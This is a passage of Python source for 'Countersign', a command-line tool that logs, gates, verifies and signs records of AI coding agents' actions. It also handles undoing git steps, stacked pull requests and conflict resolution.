        good = _print_signatures(result["signatures"])
        for problem in schema or []:
            print("Schema: " + problem)
        if schema is None:
            print("(Install the `jsonschema` package to also check the bundle against spec/agent-receipt-0.1.schema.json.)")
        return 0 if result["ok"] and good and not schema else 1
    entries = read_ledger(Path.cwd())
    result = verify_chain(entries)
    if result["ok"]:
        print(f"Record intact: {result['count']} entries, none edited, removed or reordered.")
    else:
        print(f"Record altered: entry {result['broken_at']} of {result['count']} does not match its fingerprint.")
    good = _print_signatures([cr.check_signature(x, signers) for x in entries if x.get("type") == "countersign"])
    return 0 if result["ok"] and good else 1


def cmd_export(args) -> int:
    cr = _receipts()
    try:
        bundle = cr.export_bundle(Path.cwd(), session=args.session, days=args.days)
    except cr.ReceiptError as err:
        print(err)
        return 1
    out = Path(args.out) if args.out else Path.cwd() / ".countersign" / f"receipts-{_dt.datetime.now():%Y%m%d-%H%M%S}.json"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(json.dumps(bundle, ensure_ascii=False, indent=1) + "\n", encoding="utf-8")
    s = cr.summarise(bundle["receipts"])
    print(f"Wrote {out}: {bundle['range']['count']} receipts, {s['actions']} actions, {s['paused']} paused, "
          f"{s['approved_by_person']} approved by a person.")
    if not bundle["record"]["intact"]:
        print("Warning: this folder's full record has been altered somewhere; `countersign.py verify` shows where.")
    print("It holds the commands and the first lines of their output (secrets removed). Read it before you share it.")
    return 0


def cmd_sign(args) -> int:
    cr = _receipts()
    key = Path(os.path.expanduser(args.key)) if args.key else next(
        (p for p in (Path.home() / ".ssh" / n for n in ("id_ed25519", "id_ecdsa", "id_rsa")) if p.exists()), None)
    if not key:
        print("No SSH key found. Make one with `ssh-keygen -t ed25519`, or give one with --key.")
        return 1
    try:
        entry = cr.sign(Path.cwd(), key, signer=args.signer, session=args.session)
    except cr.ReceiptError as err:
        print(err)
        return 1
    st = entry["statement"]
    print(f"Countersigned {st['entries']} entries as {entry['by']} with {entry.get('key') or key}.")
    print(f"Anyone can check it with `countersign.py verify`; teams list trusted keys in an allowed_signers file.")
    return 0


def cmd_trailers(args) -> int:
    for line in _receipts().trailers(Path.cwd()):
        print(line)
    return 0


def cmd_git_hook(args) -> int:
    cr = _receipts()
    try:
        print(cr.install_git_hook(Path.cwd()))
    except cr.ReceiptError as err:
        print(err)
        return 1
    print("Commits made after AI agent work now carry an Agent-Receipts line. Delete the hook file to stop.")
    return 0


def cmd_check(args) -> int:
    cr = _receipts()
    ok, md = cr.check_bundles(args.paths or [".countersign"], Path(args.allowed_signers) if args.allowed_signers else None,
                              require_countersign=args.require_countersign)
    print(md)
    if args.summary:
        with open(args.summary, "a", encoding="utf-8") as f:
            f.write(md + "\n")
    return 0 if ok else 1


AFTER_INSTALL = {
    "codex": "Codex skips new hooks until you trust them: open Codex, run /hooks, review the Countersign hooks and trust them.",
    "gemini": "Restart Gemini CLI. `/hooks panel` lists the Countersign hooks.",
    "antigravity": "Restart Antigravity CLI (agy). `/hooks` lists the Countersign hooks.",
}


def cmd_install(args) -> int:
    import countersign_adapters as ad
    if args.print:
        print(json.dumps(ad.plan_config(args.agent, {}), indent=2))
        return 0
    try:
        print(ad.install(args.agent, Path(args.config) if args.config else None, remove=args.remove))
    except ad.InstallError as err:
        print(err)
        return 1
    if not args.remove:
        print(AFTER_INSTALL[args.agent])
        if args.agent in ("codex", "gemini"):
            print("This agent can't show a permission prompt for a hook, so a risky step is held with an approval code: "
                  "reply `approve CS-XXXXXX` in the chat to let exactly that step run once.")
    return 0


def cmd_team_report(args) -> int:
    cr = _receipts()
    try:
        page = cr.team_report(args.bundles, Path(args.allowed_signers) if args.allowed_signers else None)
    except cr.ReceiptError as err:
        print(err)
        return 1
    out = Path(args.out) if args.out else data_dir() / "reports" / f"team-{_dt.datetime.now():%Y%m%d-%H%M%S}.html"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(page, encoding="utf-8")
    print(str(out))
    if args.open:
        webbrowser.open(out.resolve().as_uri())
    return 0


def cmd_glossary(args) -> int:
    gloss = _load_glossary()
    seen = sorted(gloss["seen"].items(), key=lambda kv: -kv[1])
    if not seen:
        print("No commands seen yet.")
        return 0
    print(f"You have seen {len(seen)} different commands and options. Most common:")
    for key, count in seen[: args.top]:
        print(f"  {count:>4}×  {key}" + (f"  —  {meaning(key)}" if meaning(key) else ""))
    return 0


def _git_repo_or_say() -> Path | None:
    top = _gitmod().toplevel(Path.cwd())
    if not top:
        print("This folder isn't inside a git repository.")
    return top


def _ts(entry: dict) -> str:
    return str(entry.get("ts") or "")[:16].replace("T", " ")


def cmd_journal(args) -> int:
    cg = _gitmod()
    items = cg.journal_entries(Path.cwd())[: max(1, args.last)]
    if not items:
        print("No git steps recorded for this folder yet.")
        return 0
    for e, undone in items:
        rec = e["git"]
        ch = rec.get("changes") or {}
        parts = [f"`{cg.short(ref)}` {cg.sha7(old)} -> {cg.sha7(new)}" for ref, (old, new) in list((ch.get("refs") or {}).items())[:4]]
        if len(ch.get("refs") or {}) > 4:
            parts.append(f"and {len(ch['refs']) - 4} more refs")
        if "head" in ch:
            before, after = ch["head"]
            if before.get("ref") != after.get("ref"):
                parts.append(f"switched {cg.short(before.get('ref')) if before.get('ref') else cg.sha7(before.get('sha'))} -> "
                             f"{cg.short(after.get('ref')) if after.get('ref') else cg.sha7(after.get('sha'))}")
        if "stash" in ch:
            parts.append(f"stash {len(ch['stash'][0])} -> {len(ch['stash'][1])} entries")
        if rec.get("snapshot"):
            parts.append("uncommitted work it threw away is saved")
        status = f"  (undone {_ts(undone)})" if undone else ""
        print(f"{e['hash'][:10]}  {_ts(e)}  {str(e.get('command', ''))[:100]}{status}")
        print("            " + ("; ".join(parts) or "no ref changes"))
    print("`countersign undo` takes back the newest one not undone yet; `--id <first characters>` picks one.")
    return 0


def _print_plan(cg, e: dict, plan: dict) -> None:
    print(f"Undo {e['hash'][:10]} · {_ts(e)} · {str(e.get('command', ''))[:120]}")
    for i, step in enumerate(plan["steps"], 1):
        print(f"  {i}. {step['say']}" + (f"  (git {' '.join(step['git'])})" if step.get("git") else ""))
    if plan["remote"]:
        print("  Not done for you, because it changes the server others use. If they haven't pulled it yet:")
        for line in plan["remote"]:
            print("    " + line)
    for w in plan["warnings"]:
        print("  Note: " + w)
    if not plan["steps"] and not plan["remote"]:
        print("  Nothing left to undo here.")


def cmd_undo(args) -> int:
    cg = _gitmod()
    project = Path.cwd()
    every = cg.journal_entries(project)
    if args.id:
        targets = [(e, u) for e, u in every if e["hash"].startswith(args.id)][:1]
        if targets and targets[0][1] and not args.again:
            print(f"{args.id} was already undone ({_ts(targets[0][1])}). `countersign undo` on that undo redoes it; --again forces this one.")
            return 1
    else:
        targets = [(e, u) for e, u in every if not u][: max(1, args.last)]
    if not targets:
        print("Nothing to undo: no git steps recorded for this folder. `countersign journal` lists what was recorded.")
        return 1
    for e, _ in targets:
        try:
            plan = cg.plan_undo(project, e)
        except cg.GitError as err:
            print(err)
            return 1
        _print_plan(cg, e, plan)
        if not args.yes:
            continue
        if not plan["steps"]:
            continue
        try:
            done = cg.apply_undo(project, e, plan)
        except cg.GitError as err:
            print(f"  STOPPED: {err}")
            return 1
        for line in done:
            print("  Done: " + line if not line.startswith("STOPPED") else "  " + line)
        if any(line.startswith("STOPPED") for line in done):
            return 1
    if not args.yes:
        print("Nothing changed yet. Run it again with --yes to do it.")
    return 0


def cmd_radar(args) -> int:
    import countersign_radar as cr
    return cr.cmd_radar(args)


def cmd_stack(args) -> int:
    cg = _gitmod()
    repo = _git_repo_or_say()
    if not repo:
        return 1
    try:
        if args.action == "save":
            if not args.chain or "," not in args.chain:
                print("Give the stack, bottom first: --chain main,feature-a,feature-b")
                return 1
            for line in cg.save_stack(repo, args.chain.split(",")):
                print(line)
            return 0
        nodes, root, how = cg.stack_nodes(repo, args.remote, args.source, args.trunk, args.chain.split(",") if args.chain else None)
        if args.action == "show":
            if not nodes:
                print(f"No stacked branches on `{root}`.")
            else:
                print("\n".join(cg.stack_lines(repo, nodes, root)))
            return 0
        if args.action == "next":
            lines = cg.stack_next(repo, nodes, root, args.remote, how)
            print("\n".join(lines) if lines else "Nothing to retarget: every pull request in the stacks targets a branch that is still open.")
            return 0
        start = args.start or cg.current_branch(repo)
        if not start:
            print("Name the branch with the fix: --from <branch>.")
            return 1
        lines = cg.chain_up(Path.cwd(), repo, start, nodes, args.test, args.dry_run, args.regenerate, load_policy(repo),
                            trust_project=args.trust_project)
    except cg.GitError as err:
        print(err)
        return 1
    print("\n".join(lines))
    return 1 if any(line.startswith("STOPPED") for line in lines) else 0


def cmd_resolve(args) -> int:
    cg = _gitmod()
    repo = _git_repo_or_say()
    if not repo:
        return 1
    try:
        report = cg.resolve(repo, load_policy(repo), args.paths or None, regenerate=args.regenerate, dry_run=args.dry_run,
                            trust_project=args.trust_project)
    except cg.GitError as err:
        print(err)
        return 1
    print("\n".join(cg.format_resolve(report)))
    if report["resolved"] and not args.dry_run:
        print("Staged; nothing was committed. Check with `git diff --cached`, then commit.")
        append(Path.cwd(), {"type": "action", "tool": "countersign", "command": "countersign resolve", "risk": "change",
                            "why": "settle conflicts that follow a rule", "what": "; ".join(f"{p}: {h}" for p, h in report["resolved"])[:400],
                            "ok": True, "changed": True, "files": [p for p, _ in report["resolved"]]})
    return 1 if report["escalate"] or report["pending"] else 0


def cmd_policy(args) -> int:
    if args.trust:
        path = Path.cwd() / ".countersign.json"
        rules = _read_rules(path)
        if not rules:
            print("There is no .countersign.json here to trust.")
            return 1
        base = copy.deepcopy(DEFAULT_POLICY)
        user = _read_rules(data_dir() / "policy.json")
        if user:
            _merge(base, user)
        loose = _loosening(base, rules)
        if not loose:
            print("This project's rules only make Countersign stricter, so they already apply. Nothing to trust.")
            return 0
        print("This project's .countersign.json makes Countersign less careful:")
        for _, what in loose:
            print("  - " + what)
        trust_rules(path)
        print("Trusted this exact file: those parts apply from now on. If the file changes, they stop until you trust it again.")
        return 0
    if args.init:
        target = Path.cwd() / ".countersign.json"
        if target.exists():
            print(f"{target} already exists; not changed.")
            return 1
        target.write_text(json.dumps({"gates": DEFAULT_POLICY["gates"], "allow": [], "rules": DEFAULT_POLICY["rules"],
                                      "protected_branches": DEFAULT_POLICY["protected_branches"],
                                      "git": {"levels": {"commit": "off", "push": "ask", "force_push": "ask", "remote_delete": "ask",
                                                         "merge_pr": "ask"},
                                              "never_merge_into": [], "attribution": "off", "conflict_markers": "ask"}},
                                     indent=2) + "\n", encoding="utf-8")
        print(f"Wrote {target}. Gates and git levels take ask, deny or off. `countersign policy --levels` lists the git levels.")
        return 0
    if args.levels:
        policy = load_policy(Path.cwd())
        print("Git steps, by how reversible they are. Unset levels follow the gate of their kind.")
        for name, meaning_ in GIT_LEVELS.items():
            value = ((policy.get("git") or {}).get("levels") or {}).get(name)
            print(f"  {name:<16} {value or '(follows the gate)':<20} {meaning_}")
        return 0
    print(json.dumps(load_policy(Path.cwd()), indent=2))
    return 0


def main(argv: list | None = None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    if argv[:1] == ["hook"]:
        agent = argv[argv.index("--agent") + 1] if "--agent" in argv[:-1] else "claude"
        return run_hook(argv[1] if len(argv) > 1 else "", agent)
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8")
        except Exception:
            pass
    parser = argparse.ArgumentParser(prog="countersign", description="Understand, approve and prove what an AI agent does.")
    parser.add_argument("--version", action="version", version=f"Countersign {VERSION}")
    sub = parser.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("explain", help="what a command does, its risk and its undo")
    p.add_argument("command")
    p.set_defaults(fn=cmd_explain)
    p = sub.add_parser("log", help="the latest ledger entries for this folder")
    p.add_argument("--last", type=int, default=20)
    p.set_defaults(fn=cmd_log)
    p = sub.add_parser("report", help="the AI activity report (HTML)")
    p.add_argument("--days", type=int, default=None)
    p.add_argument("--out")
    p.add_argument("--open", action="store_true")
    p.set_defaults(fn=cmd_report)
    p = sub.add_parser("verify", help="checks that the record (or a receipt bundle) was not edited, and its countersignatures")
    p.add_argument("bundle", nargs="?", help="a bundle made by `export` (default: this folder's record)")
    p.add_argument("--allowed-signers", help="an allowed_signers file listing trusted keys, as git uses")
    p.set_defaults(fn=cmd_verify)
    p = sub.add_parser("export", help="writes this folder's record as an Agent Receipt bundle (open format)")
    p.add_argument("--session", help="only this session (its id or the start of it)")
    p.add_argument("--days", type=int, help="only the last N days")
    p.add_argument("--out", help="where to write it (default: .countersign/receipts-<time>.json)")
    p.set_defaults(fn=cmd_export)
    p = sub.add_parser("sign", help="countersign the record with your SSH key, after reviewing it")
    p.add_argument("--key", help="your SSH key (default: ~/.ssh/id_ed25519); a .pub path uses ssh-agent")
    p.add_argument("--signer", help="the name to sign as (default: your git email)")
    p.add_argument("--session", help="sign up to the end of this session instead of the whole record")
    p.set_defaults(fn=cmd_sign)
    p = sub.add_parser("trailers", help="commit-message trailers for the agent work since the last commit")
    p.set_defaults(fn=cmd_trailers)
    p = sub.add_parser("git-hook", help="install a git hook that adds those trailers to each commit")
    p.add_argument("action", choices=["install"])
    p.set_defaults(fn=cmd_git_hook)
    p = sub.add_parser("check", help="verify receipt bundles, e.g. in a pull request (Markdown summary)")
    p.add_argument("paths", nargs="*", help="bundle files or folders (default: .countersign)")
    p.add_argument("--allowed-signers")
    p.add_argument("--require-countersign", action="store_true", help="fail unless every bundle is countersigned")
    p.add_argument("--summary", help="also append the summary to this file (e.g. $GITHUB_STEP_SUMMARY)")
    p.set_defaults(fn=cmd_check)
    p = sub.add_parser("install", help="add Countersign's hooks to Codex CLI, Gemini CLI or Antigravity CLI")
    p.add_argument("agent", choices=["codex", "gemini", "antigravity"])
    p.add_argument("--config", help="the agent's hooks file (default: its usual place in your home folder)")
    p.add_argument("--print", action="store_true", help="only show the hooks it would add")
    p.add_argument("--remove", action="store_true", help="take Countersign's hooks out again")
    p.set_defaults(fn=cmd_install)
    p = sub.add_parser("team-report", help="one report from several people's bundles")
    p.add_argument("bundles", nargs="+")
    p.add_argument("--allowed-signers")
    p.add_argument("--out")
    p.add_argument("--open", action="store_true")
    p.set_defaults(fn=cmd_team_report)
    p = sub.add_parser("glossary", help="the commands you have seen most")
    p.add_argument("--top", type=int, default=30)
    p.set_defaults(fn=cmd_glossary)
    p = sub.add_parser("policy", help="the rules in force")
    p.add_argument("--init", action="store_true")
    p.add_argument("--levels", action="store_true", help="list the git levels and what they are set to")
    p.add_argument("--trust", action="store_true", help="let this project's .countersign.json loosen Countersign (until it changes)")
    p.set_defaults(fn=cmd_policy)
    p = sub.add_parser("journal", help="the git steps recorded here, with what each changed")
    p.add_argument("--last", type=int, default=15)
    p.set_defaults(fn=cmd_journal)
    p = sub.add_parser("undo", help="put back what a recorded git step changed (shows the plan; --yes does it)")
    p.add_argument("--yes", action="store_true", help="do it (without it, only the plan is shown)")
    p.add_argument("--last", type=int, default=1, help="undo the newest N steps not undone yet, newest first")
    p.add_argument("--id", help="the step to undo (first characters of its id, from `journal`)")
    p.add_argument("--again", action="store_true", help="with --id: undo it even if it was undone before")
    p.set_defaults(fn=cmd_undo)
    p = sub.add_parser("radar", help="which open pull requests will clash, including clashes git can't see")
    p.add_argument("--repo", action="append", help="a local clone to scan (repeat for several; default: this folder)")
    p.add_argument("--remote", default="origin")
    p.add_argument("--source", default="auto", choices=["auto", "gh", "glab", "az", "refs"],
                   help="where the pull requests come from (auto: the host's tool, else the remote's pull-request refs)")
    p.add_argument("--base", help="only pull requests into this branch (with --branches: the branch they target)")
    p.add_argument("--branches", nargs="+", help="compare these branches (patterns) instead of pull requests, e.g. 'feature/*'")
    p.add_argument("--checks", help="comma-separated checkers: alembic,django,flyway,prisma,sqlnumbers,protobuf,openapi,lockfiles")
    p.add_argument("--since-days", type=int, default=90, help="from refs: skip pull requests with no commit in this many days")
    p.add_argument("--no-fetch", action="store_true", help="use what is already fetched instead of fetching the pull requests")
    p.add_argument("--json", help="also write the result as JSON")
    p.add_argument("--out", help="write the HTML dashboard here")
    p.add_argument("--open", action="store_true", help="open the HTML dashboard")
    p.add_argument("--teams", help="a JSON file of teams (team -> [people] or person -> team) for the dashboard")
    p.add_argument("--summary", help="append a Markdown summary here (e.g. $GITHUB_STEP_SUMMARY)")
    p.add_argument("--fail-on", default="never", choices=["never", "breaks", "conflict", "check"],
                   help="exit 1 when a clash this serious (or worse) is found")
    p.set_defaults(fn=cmd_radar)
    p = sub.add_parser("stack", help="stacked pull requests: show them, what to retarget next, or carry a fix up the chain")
    p.add_argument("action", nargs="?", default="show", choices=["show", "next", "chain-up", "save"])
    p.add_argument("--from", dest="start", help="chain-up: the branch with the fix (default: the current branch)")
    p.add_argument("--chain", help="the stack, bottom first, comma-separated (default: worked out from pull requests or branches)")
    p.add_argument("--trunk", help="the trunk branch (default: main, master, trunk, develop or dev)")
    p.add_argument("--test", help="chain-up: the command that must pass after each merge, e.g. 'pytest -q'")
    p.add_argument("--regenerate", action="store_true", help="chain-up: regenerate conflicted lockfiles with their package manager")
    p.add_argument("--dry-run", action="store_true", help="chain-up: only show the order")
    p.add_argument("--trust-project", action="store_true", help="also run regenerate commands set in this repository's .countersign.json")
    p.add_argument("--remote", default="origin")
    p.add_argument("--source", default="auto", choices=["auto", "gh", "glab", "az", "local"])
    p.set_defaults(fn=cmd_stack)
    p = sub.add_parser("resolve", help="settle conflicts that follow a rule (changelogs, lockfiles); explain the rest")
    p.add_argument("paths", nargs="*", help="only these files (default: every conflicted file)")
    p.add_argument("--regenerate", action="store_true", help="run the package manager to regenerate conflicted lockfiles")
    p.add_argument("--dry-run", action="store_true", help="only say what it would do")
    p.add_argument("--trust-project", action="store_true", help="also run regenerate commands set in this repository's .countersign.json")
    p.set_defaults(fn=cmd_resolve)
    args = parser.parse_args(argv)
    return args.fn(args)


if __name__ == "__main__":
    sys.exit(main())
